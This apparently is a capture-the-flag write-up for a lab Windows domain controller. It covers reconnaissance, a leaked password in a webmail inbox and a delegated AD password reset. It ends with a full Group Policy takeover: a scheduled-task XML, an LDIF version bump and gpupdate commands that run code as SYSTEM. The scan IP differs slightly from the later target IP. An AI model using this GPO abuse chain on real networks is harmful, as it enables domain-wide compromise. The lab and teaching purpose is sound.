![cover](images/oathvault/cover.jpg)

## Overview

<strong>Difficulty:</strong> Medium | <strong>OS:</strong> Windows | <strong>Points:</strong> 50

Oathvault is a medium Windows domain controller with a small webmail portal on port 10000. The inbox leaks a support account, BloodHound shows a delegated password reset, and the reset account has write access to a GPO linked to the Domain Controllers OU. From there we plant a Group Policy Preferences scheduled task, bump the GPO version, force a refresh, and let the task run as SYSTEM on the DC.

![the Oathvault machine page on the competition platform](images/oathvault/platform_machines.png)

## Recon

```bash
# Nmap 7.98 scan initiated Sun Dec 13 17:05:07 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.112.28
Nmap scan report for 10.10.112.28
Host is up (0.22s latency).
Not shown: 65514 filtered tcp ports (no-response)
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
10000/tcp open  snet-sensor-mgmt
49458/tcp open  unknown
49459/tcp open  unknown
49469/tcp open  unknown
49478/tcp open  unknown
49664/tcp open  unknown
49667/tcp open  unknown
49669/tcp open  unknown

# Nmap done at Sun Dec 13 17:06:13 2026 -- 1 IP address (1 host up) scanned in 65.91 seconds
```

The reverse name on this address is a stale platform PTR from an earlier spawn on the same lab IP, so we go by the IP and the service set.

The host is a domain controller, and port 10000 is webmail.

```bash
$ nxc smb 10.10.112.26
SMB 10.10.112.26 445 OATHVAULT-DC [*] Windows Server 2022 Build 20348 (name:OATHVAULT-DC) (domain:oathvault.ulfr)
```

```bash
$ curl -s http://10.10.112.26:10000/ | grep -o "<title>.*</title>"
<title>Oathvault Mail</title>
```

## Foothold: the webmail inbox

The webmail administrator account has a guessable lab password, `admin / Oathvault`. The inbox holds the handover mail every admin writes before going on leave. The mail from Ama Boateng is titled `Re: Mira's account handover` and it leaks the support account.

![the Oathvault Mail login page](images/oathvault/oathvault_webmail_login.png)

![the webmail login with admin credentials](images/oathvault/oathvault_webmail_filled.png)

```bash
Domain account: OATHVAULT\mira.owusu
Temporary password: Mira-Cache-2026!
The handover share has the service notes if she needs them.
```

![the handover mail leaking mira.owusu's temporary password](images/oathvault/oathvault_webmail_inbox.png)

## User access and the handover share

mira.owusu is in Remote Management Users, so WinRM works with the temporary password. The handover share carries the user flag.

```bash
$ nxc winrm 10.10.112.26 -u mira.owusu -p 'Mira-Cache-2026!'
[+] oathvault.ulfr\mira.owusu:Mira-Cache-2026! (Pwn3d!)
$ smbclient //10.10.112.26/handover -U 'oathvault.ulfr\mira.owusu%Mira-Cache-2026!' -c 'get user.txt'
nestcon{user_4f1a8251849618ab}
```

## Enumeration: the delegated edge

BloodHound from mira shows one useful path. mira is in Helpdesk. Helpdesk holds `User-Force-Change-Password` on `svc_policy`. svc_policy is in Policy-Operators, and Policy-Operators has `GenericWrite` on the GPO `{15ACD939-B1FA-4223-9284-EC95A8932E44}`, which is linked to the Domain Controllers OU.

Reset svc_policy's password through the ADSI object. The WinRM command runs as mira and does not need a session on the victim.

```bash
$ nxc winrm 10.10.112.26 -u mira.owusu -p 'Mira-Cache-2026!' -X \
  "(New-Object DirectoryServices.DirectorySearcher('(sAMAccountName=svc_policy)')).FindOne().GetDirectoryEntry().Invoke('SetPassword','SvcPol-Wulf#2026!')"
```

The same change works over MS-RPC and prints nothing on success:

```bash
$ rpcclient -U 'oathvault.ulfr\mira.owusu%Mira-Cache-2026!' 10.10.112.26 \
    -c "setuserinfo2 svc_policy 23 'SvcPol-Wulf#2026!'"
```

Verify the new password authenticates:

```bash
$ nxc smb 10.10.112.26 -u svc_policy -p 'SvcPol-Wulf#2026!'
SMB 10.10.112.26 445 OATHVAULT-DC [+] oathvault.ulfr\svc_policy:SvcPol-Wulf#2026!
```

## Privilege escalation: GPO takeover through SYSVOL

GenericWrite on the GPO gives svc_policy write access to the GPO's SYSVOL files and its LDAP object. We add a Group Policy Preferences Scheduled Tasks XML that registers an `ImmediateTaskV2` running as SYSTEM, then bump the GPO version so the DC sees the change.

```bash
<?xml version="1.0" encoding="utf-16"?>
<ScheduledTasks clsid="{CC63F200-7309-4ba0-B154-A71CD118DBCC}">
<ImmediateTaskV2 clsid="{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}" name="svcpol" image="0" changed="2026-12-13 00:00:00" uid="{11111111-2222-3333-4444-555555555555}" userContext="0" removePolicy="0">
<Properties action="C" name="svcpol" runAs="NT AUTHORITY\SYSTEM" logonType="S4U">
<Task version="1.3">
<RegistrationInfo><Author>NT AUTHORITY\SYSTEM</Author><Description>x</Description></RegistrationInfo>
<Principals><Principal id="Author"><UserId>NT AUTHORITY\SYSTEM</UserId>
<RunLevel>HighestAvailable</RunLevel><LogonType>S4U</LogonType></Principal></Principals>
<Settings><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy><DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries><StopIfGoingOnBatteries>false</StopIfGoingOnBatteries><AllowHardTerminate>true</AllowHardTerminate><StartWhenAvailable>true</StartWhenAvailable><RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable><AllowStartOnDemand>true</AllowStartOnDemand><Enabled>true</Enabled><Hidden>false</Hidden><RunOnlyIfIdle>false</RunOnlyIfIdle><WakeToRun>false</WakeToRun><ExecutionTimeLimit>PT72H</ExecutionTimeLimit><Priority>7</Priority></Settings>
<Actions Context="Author"><Exec><Command>cmd.exe</Command>
<Arguments>/c whoami &gt; \\oathvault.ulfr\SYSVOL\oathvault.ulfr\Policies\{15ACD939-B1FA-4223-9284-EC95A8932E44}\Machine\out_flag1.txt 2&gt;&amp;1 &amp; type C:\Users\Administrator\Desktop\root.txt &gt;&gt; \\oathvault.ulfr\SYSVOL\oathvault.ulfr\Policies\{15ACD939-B1FA-4223-9284-EC95A8932E44}\Machine\out_flag1.txt 2&gt;&amp;1</Arguments></Exec></Actions><Triggers><TimeTrigger>
<StartBoundary>%LocalTimeXmlEx%</StartBoundary><EndBoundary>%LocalTimeXmlEx%</EndBoundary><Enabled>true</Enabled></TimeTrigger></Triggers>
</Task>
</Properties></ImmediateTaskV2>
</ScheduledTasks>
```

Two supporting files. A minimal GPT.INI at the GPO root, and an LDAP modify that bumps the version and registers the Group Policy Preferences CSE with the Scheduled Tasks tool extension:

```bash
[General]
Version=131082
```

<strong>Download:</strong> [GPT.INI](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/oathvault/GPT.INI)

```bash
dn: CN={15ACD939-B1FA-4223-9284-EC95A8932E44},CN=Policies,CN=System,DC=oathvault,DC=ulfr
changetype: modify
replace: versionNumber
versionNumber: 131082
-
replace: gPCMachineExtensionNames
gPCMachineExtensionNames:: W3tBQURDRUQ2NC03NDZDLTQ2MzMtQTk3Qy1ENjEzNDkwNDY1Mjd9e0NBQjU0NTUyLURFRUEtNDY5MS04MTdFLUVENEE0RDFBRkM3Mn1d
```

Upload the XML to `Machine\Preferences\ScheduledTasks`, put GPT.INI at the GPO root, and apply the LDIF:

```bash
$ smbclient //10.10.112.26/SYSVOL -U 'oathvault.ulfr\svc_policy%SvcPol-Wulf#2026!' \
  -c 'cd oathvault.ulfr\Policies\{15ACD939-B1FA-4223-9284-EC95A8932E44}\Machine; mkdir Preferences; cd Preferences; mkdir ScheduledTasks; cd ScheduledTasks; put ScheduledTasks.xml'
$ smbclient //10.10.112.26/SYSVOL -U 'oathvault.ulfr\svc_policy%SvcPol-Wulf#2026!' \
  -c 'cd oathvault.ulfr\Policies\{15ACD939-B1FA-4223-9284-EC95A8932E44}; put GPT.INI'
$ ldapmodify -x -H ldap://10.10.112.26 -D 'svc_policy@oathvault.ulfr' -w 'SvcPol-Wulf#2026!' -f mod.ldif
modifying entry "CN={15ACD939-B1FA-4223-9284-EC95A8932E44},CN=Policies,CN=System,DC=oathvault,DC=ulfr"
```

<strong>Download:</strong> [mod.ldif](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/oathvault/mod.ldif)

<strong>Download:</strong> [ScheduledTasks.xml](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/oathvault/ScheduledTasks.xml)

Force a policy refresh as mira. The machine policy poll on this box runs every 20 seconds, and the Scheduled Tasks CSE applies the task as SYSTEM:

```bash
$ nxc winrm 10.10.112.26 -u mira.owusu -p 'Mira-Cache-2026!' -X 'gpupdate /force'
User Policy update has completed successfully.
```

The task writes `whoami` and the administrator's root flag into the GPO's Machine folder on SYSVOL. That share is readable by svc_policy, so we read the loot:

```bash
$ smbclient //10.10.112.26/SYSVOL -U 'oathvault.ulfr\svc_policy%SvcPol-Wulf#2026!' \
  -c 'cd oathvault.ulfr\Policies\{15ACD939-B1FA-4223-9284-EC95A8932E44}\Machine; get out_flag1.txt'
whoami: nt authority\system
root:   nestcon{Root_f75eb6a5c4851355}
```

![the full GPO chain: password reset, SYSVOL plant, gpupdate, SYSTEM output](images/oathvault/oathvault_terminal.png)

## What made it reliable

The CSE poll and the version cache make this timing sensitive. If the DC has seen the same version, it skips the edit. We re-applied the LDIF, re-uploaded the XML, forced a refresh, waited 25 seconds, and checked again. The XML must be UTF-16 with the matching declaration, use `ImmediateTaskV2` with the `{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}` clsid, and keep `%LocalTimeXmlEx%` in both trigger boundaries. Bump GPT.INI and the LDAP `versionNumber` together. On a fresh spawn, reset svc_policy first; its original password does not work.

## Flags

```bash
user  nestcon{user_4f1a8251849618ab}
root  nestcon{Root_f75eb6a5c4851355}
```

## Attack chain

```bash
Nmap --> 53, 88, 389, 445, 5985, 10000 (OATHVAULT-DC, oathvault.ulfr)
  |
  v
webmail admin:Oathvault --> handover mail
  |
  v
mira.owusu / Mira-Cache-2026! --> WinRM --> handover share --> user flag
  |
  v
Helpdesk --User-Force-Change-Password--> svc_policy
  |
  v
Policy-Operators --GenericWrite--> GPO {15ACD939...} on the DC OU
  |
  v
plant GPP task (ImmediateTaskV2, SYSTEM) + GPT.INI + LDAP version bump
  |
  v
gpupdate /force --> CSE runs the task --> SYSTEM writes loot to SYSVOL
  |
  v
read out_flag1.txt --> root flag
```
